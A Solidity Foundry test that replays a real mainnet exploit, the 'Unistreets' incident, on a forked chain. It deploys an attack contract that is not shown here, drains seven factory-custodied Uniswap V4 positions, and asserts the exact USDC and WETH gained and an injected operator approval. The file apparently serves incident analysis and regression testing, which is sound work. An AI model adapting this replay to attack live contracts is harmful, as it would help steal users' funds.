// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import { Test } from "forge-std/Test.sol";

import { UnistreetsForkAttack } from "../src/UnistreetsForkAttack.sol";
import { IERC20 } from "../src/interfaces/IERC20.sol";
import { IPositionManager } from "../src/interfaces/IPositionManager.sol";

/// @notice Exact Ethereum-mainnet replay of the Unistreets incident.
/// @dev Set ETH_RPC_URL to an archive RPC and run:
///      forge test --match-contract ForkReplayTest -vv
///      The suite skips itself when ETH_RPC_URL is absent, so the local
///      regression suite remains runnable without any network access.
contract ForkReplayTest is Test {
    address internal constant ATTACKER = 0xc94e23C58b9b2998eDB7ABC8F99393FEaD985076;
    address internal constant FACTORY = 0xFB60CD0B36aD4bD839b91767a6Ad9055AB6aD825;
    IPositionManager internal constant POSM = IPositionManager(0xbD216513d74C8cf14cf4747E6AaA6420FF64ee9e);
    IERC20 internal constant USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IERC20 internal constant WETH = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);

    uint256 internal constant FORK_BLOCK = 25_692_310; // parent of exploit block 25,692,311
    uint256 internal constant EXPECTED_USDC = 17_743_907_229; // 17,743.907229 USDC
    uint256 internal constant EXPECTED_WETH = 7_209_570_881_911_319; // 0.007209570881911319 WETH

    function setUp() public {
        string memory rpc = vm.envOr("ETH_RPC_URL", string(""));
        if (bytes(rpc).length == 0) {
            vm.skip(true);
            return;
        }

        vm.createSelectFork(rpc, FORK_BLOCK);
        vm.label(ATTACKER, "AttackerEOA");
        vm.label(FACTORY, "LaunchpadFactoryAuto");
        vm.label(address(POSM), "V4PositionManager");
        vm.label(address(USDC), "USDC");
        vm.label(address(WETH), "WETH");
    }

    function testForkReplay() public {
        // The seven factory-custodied positions and their currencies, taken
        // from the incident trace.
        uint256[] memory tokenIds = new uint256[](7);
        address[] memory cur0 = new address[](7);
        address[] memory cur1 = new address[](7);

        (tokenIds[0], cur0[0], cur1[0]) = (360_162, 0x3Bf4118F8862857872e6c13f87743Ab05a52Bc7D, address(USDC));
        (tokenIds[1], cur0[1], cur1[1]) = (364_347, address(USDC), 0xAa145d7f316e0EaC3DDb163331CA770F2eb5307f);
        (tokenIds[2], cur0[2], cur1[2]) = (360_385, 0x954727c49CBD6e2432E7Ad7533232b53e2dc81FC, address(WETH));
        (tokenIds[3], cur0[3], cur1[3]) = (363_137, 0xBac02f09e4A734086184064acf885d6C9e686c57, address(WETH));
        (tokenIds[4], cur0[4], cur1[4]) = (363_145, address(WETH), 0xd096a97331331D1eAeBFFb4EDCC48C74D8E04d70);
        (tokenIds[5], cur0[5], cur1[5]) = (363_678, 0x3Fd263E3baDea86b6dAC10f331A60949E75657e6, address(WETH));
        (tokenIds[6], cur0[6], cur1[6]) = (364_293, 0x593Cc7d69be66Fa37746DB9437baD571EE3D36e9, address(WETH));

        uint256 usdcBefore = USDC.balanceOf(ATTACKER);
        uint256 wethBefore = WETH.balanceOf(ATTACKER);
        assertEq(usdcBefore, 0, "attacker starts with no USDC");
        assertEq(wethBefore, 0, "attacker starts with no WETH");

        assertEq(POSM.balanceOf(FACTORY), 15, "factory custody count before");
        for (uint256 i; i < tokenIds.length; i++) {
            assertEq(POSM.ownerOf(tokenIds[i]), FACTORY, "victim position owner");
        }

        vm.startPrank(ATTACKER, ATTACKER);
        UnistreetsForkAttack attack = new UnistreetsForkAttack();
        vm.stopPrank();

        attack.attack(tokenIds, cur0, cur1);

        emit log_named_decimal_uint("attacker USDC gain", USDC.balanceOf(ATTACKER) - usdcBefore, 6);
        emit log_named_decimal_uint("attacker WETH gain", WETH.balanceOf(ATTACKER) - wethBefore, 18);
        emit log_named_uint("factory custody before", 15);
        emit log_named_uint("factory custody after", POSM.balanceOf(FACTORY));

        assertEq(USDC.balanceOf(ATTACKER) - usdcBefore, EXPECTED_USDC, "USDC gain");
        assertEq(WETH.balanceOf(ATTACKER) - wethBefore, EXPECTED_WETH, "WETH gain");
        assertEq(POSM.balanceOf(FACTORY), 8, "seven positions burned, no new position");
        assertTrue(POSM.isApprovedForAll(FACTORY, address(attack)), "injected operator approval");
    }
}
